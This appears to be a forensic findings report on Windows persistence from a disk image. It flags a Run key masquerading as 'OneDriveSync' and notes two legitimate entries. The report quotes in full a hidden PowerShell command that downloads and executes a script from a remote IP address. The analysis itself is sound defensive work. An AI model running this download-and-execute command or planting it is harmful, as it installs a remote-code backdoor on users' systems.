## Persistence Findings

I found **3 persistence mechanisms**, including **1 highly suspicious one**:

### Malicious Persistence

**Run Key: `OneDriveSync`** ⚠️ **MALICIOUS**
- **Location:** `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- **Command:** 
  ```
  powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"
  ```
- **Last Written:** 2026-03-14 22:58:03
- **Why it's malicious:** 
  - Uses PowerShell with `-nop` (no profile) and `-w hidden` (hidden window) to hide execution
  - `IEX` (Invoke-Expression) downloads and **executes arbitrary code from a remote server** (http://198.51.100.147/s.ps1)
  - Masquerades as "OneDriveSync" to blend in with legitimate Windows services
  - This is a classic remote code execution (RCE) backdoor pattern

### Legitimate Persistence

**Run Key: `SecurityHealth`**
- **Location:** `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- **Command:** `%windir%\system32\SecurityHealthSystray.exe`
- **Last Written:** 2026-03-14 22:58:03
- **Status:** Legitimate Windows Defender system tray utility

**Scheduled Task: `MicrosoftEdgeUpdateTaskMachineCore`**
- **Location:** `disk/Windows/System32/Tasks/MicrosoftEdgeUpdateTaskMachineCore`
- **Status:** Legitimate Microsoft Edge auto-update task

### Limitations
- User-specific Run keys (NTUSER.DAT) could not be examined—there may be additional user-level persistence
- Windows services could not be examined—services registry was unavailable

**Recommendation:** The OneDriveSync Run key is clearly a backdoor and should be treated as a confirmed compromise indicator. The remote host at 198.51.100.147 likely delivered the malicious payload.